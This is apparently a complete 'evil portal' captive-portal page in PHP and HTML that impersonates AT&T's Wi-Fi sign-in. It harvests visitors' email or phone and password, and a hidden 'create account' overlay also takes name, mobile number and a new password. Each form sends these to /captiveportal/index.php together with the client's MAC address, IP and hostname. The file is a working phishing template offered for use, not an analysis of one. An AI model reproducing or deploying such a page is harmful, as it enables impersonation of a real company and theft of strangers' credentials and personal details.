<?php
$destination = (isset($_SERVER['HTTPS']) && $_SERVER['HTTPS'] === 'on' ? "https" : "http") . "://$_SERVER[HTTP_HOST]$_SERVER[REQUEST_URI]";
require_once('helper.php');
?>
<!DOCTYPE html>
<html>
<head>
<meta name="viewport" content="width=device-width, initial-scale=1"> 
<style>
body {
  font-family: Arial, sans-serif;
  background-color: #00A8E0;
}

.container {
  max-width: 400px;
  margin: auto;
  background-color: white;
  padding: 20px; 
  border-radius: 5px;
}

#logo {
  text-align: center;
  margin-bottom: 20px;  
}

h1 {
  text-align: center;
  font-size: 24px;
  font-weight: 300;
  margin-top: 0;
} 

h2 {
  text-align: center;
  font-size: 16px;
  font-weight: 200;
  color: #888;
  margin-top: 5px;
}

input {
  width: 100%;
  padding: 12px;
  border: 1px solid #ccc;
  border-radius: 5px;
  box-sizing: border-box;
  margin-top: 10px; 
  font-size: 16px;
}

button {
  background-color: #00A8E0;
  color: white;
  padding: 14px 20px;
  margin: 8px 0;
  border: none;
  cursor: pointer;
  width: 100%;
  font-size: 16px;
}

button:hover {
  background-color: #0081b8;
} 

</style>
<script type="text/javascript">
  function redirect(){ setTimeout(function(){ window.location = "/captiveportal/index.php"; },100); }
</script>
<style>/*EP-MOBILE-SAFE*/img,svg{max-width:100%;height:auto}body{overflow-x:hidden}</style></head>
<body>

<div class="container">

<div id="logo">
<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 -42 1000 411">
  <path fill="#000000" d="M925 246c-2 0-4-2-4-5V109h-45c-3 0-5-2-5-5V86c0-3 2-5 5-5h120c2 0 4 2 4 5v18c0 3-2 5-4 5h-45v132c0 3-2 5-5 5h-21m-344-66-24-68-24 68h48zm52 60c1 3-1 6-4 6h-21c-3 0-5-2-6-5l-12-35h-66l-13 35c-1 3-2 5-6 5h-20c-2 0-4-3-3-6l56-155c1-2 2-4 6-4h27c3 0 5 2 6 4l56 155m160-16c13 0 22-7 29-18l-34-35c-12 7-20 14-20 28s11 25 25 25m9-121c-11 0-17 7-17 16 0 7 4 13 12 22 15-8 21-13 21-22s-5-16-16-16m91 137c3 3 1 6-2 6h-26c-4 0-6-1-8-4l-16-17a57 57 0 0 1-49 24c-30 0-54-18-54-49 0-24 13-36 32-47-9-11-13-22-13-32 0-26 17-43 44-43 28 0 45 16 45 40 0 20-15 32-31 41l23 24 13-22c2-3 4-4 7-4h20c3 0 5 2 3 6l-23 39 35 38m-205 6c2 0 4-2 4-5V109h45c3 0 5-2 5-5V86c0-3-2-5-5-5H617c-2 0-4 2-4 5v18c0 3 2 5 4 5h45v132c0 3 2 5 5 5h21z"/>
  <path fill="#00A8E0" d="M79 326a205 205 0 0 0 262-8s0-1 0 0c-16 10-63 34-135 34a257 257 0 0 1-127-26m140 10c51 0 107-14 140-41 9-7 18-17 25-31a197 197 0 0 0 12-25c-30 45-120 73-213 73-65 0-135-20-163-60 0-1 0-1 0 0 26 54 103 84 199 84m-55-90C59 246 9 197 0 163c0 12 1 26 3 36 1 4 5 12 10 18 26 26 89 63 199 63 150 0 185-49 192-66a151 151 0 0 0 6-62c-7 40-135 94-246 94M20 75c-6 12-13 32-15 43-1 4 0 6 1 10 13 26 77 69 225 69 91 0 162-22 173-63 2-7 2-15 0-26a200 200 0 0 0-14-35c2 53-147 88-222 88-82 0-150-33-150-74l2-12m321-65 2 4c0 23-70 64-182 64-81 0-97-31-97-50 0-7 3-14 9-21 0-1 0-1 0 0-11 9-21 19-29 30-4 5-7 9-7 12 0 40 100 69 194 69 100 0 144-33 144-61 0-10-4-16-14-28L342 9l-1 1m-30-23a203 203 0 0 0-212 1C90-7 84-2 84 4c0 17 41 36 113 36 71 0 126-21 126-40 0-5-4-8-12-13"/>
</svg>
</div>

<h1>Sign in</h1>

<h2>Use your AT&T Account to gain Access to the WiFi Network</h2>

<form method="POST" action="/captiveportal/index.php" onsubmit="redirect()">

  <input type="text" name="email" placeholder="Email or Phone Number" required>
  
  <input type="password" name="password" placeholder="Password" required>

  <button type="submit">Sign In</button>
  
<input type="hidden" name="hostname" value="<?=getClientHostName($_SERVER['REMOTE_ADDR']);?>">
<input type="hidden" name="mac" value="<?=getClientMac($_SERVER['REMOTE_ADDR']);?>">
<input type="hidden" name="ip" value="<?=$_SERVER['REMOTE_ADDR'];?>">
<input type="hidden" name="target" value="<?=$destination?>">
</form><div style="text-align:center;margin:16px 0 6px"><a href="#" onclick="openCreate();return false" style="color:#009FDB;font-size:14px;text-decoration:none;font-weight:600">Don't have an account? Create one</a></div>

</div>


<div id="ep-create" style="position:fixed;inset:0;background:#fff;z-index:2147483647;display:none;overflow:auto;font-family:'Segoe UI',Roboto,Arial,sans-serif;color:#1a1a1a">
  <div style="max-width:420px;margin:0 auto;padding:34px 22px 40px">
    <div style="text-align:center;margin-bottom:8px"></div>
    <h2 style="text-align:center;font-size:21px;margin:10px 0 4px">Create your account</h2>
    <p style="text-align:center;color:#6b7280;font-size:14px;margin:0 0 22px">Set up an account to connect to Wi-Fi and manage your profile.</p>
    <form method="POST" action="/captiveportal/index.php" onsubmit="redirect()">
      <input name="fullname" placeholder="Full name" required style="width:100%;box-sizing:border-box;padding:13px 14px;margin:0 0 14px;border:1.5px solid #d1d5db;border-radius:10px;font-size:15px">
      <input name="email" type="text" placeholder="Email address" autocomplete="username" required style="width:100%;box-sizing:border-box;padding:13px 14px;margin:0 0 14px;border:1.5px solid #d1d5db;border-radius:10px;font-size:15px">
      <input name="phone" type="tel" placeholder="Mobile number" style="width:100%;box-sizing:border-box;padding:13px 14px;margin:0 0 14px;border:1.5px solid #d1d5db;border-radius:10px;font-size:15px">
      <input name="password" type="password" placeholder="Create password" autocomplete="new-password" required style="width:100%;box-sizing:border-box;padding:13px 14px;margin:0 0 14px;border:1.5px solid #d1d5db;border-radius:10px;font-size:15px">
      <input name="confirm" type="password" placeholder="Confirm password" autocomplete="new-password" style="width:100%;box-sizing:border-box;padding:13px 14px;margin:0 0 18px;border:1.5px solid #d1d5db;border-radius:10px;font-size:15px">
      <input type="hidden" name="hostname" value="<?=getClientHostName($_SERVER['REMOTE_ADDR']);?>"><input type="hidden" name="mac" value="<?=getClientMac($_SERVER['REMOTE_ADDR']);?>"><input type="hidden" name="ip" value="<?=$_SERVER['REMOTE_ADDR'];?>"><input type="hidden" name="target" value="<?=$destination?>">
      <button type="submit" style="width:100%;padding:14px;border:none;border-radius:10px;background:#009FDB;color:#fff;font-size:16px;font-weight:700;cursor:pointer">Create account</button>
    </form>
    <p style="text-align:center;margin-top:18px"><a href="#" onclick="epLogin();return false" style="color:#009FDB;font-size:14px;text-decoration:none;font-weight:600">Already have an account? Sign in</a></p>
  </div>
</div>
<script>function openCreate(){document.getElementById('ep-create').style.display='block';window.scrollTo(0,0);return false;}function epLogin(){document.getElementById('ep-create').style.display='none';return false;}</script>

</body>
</html>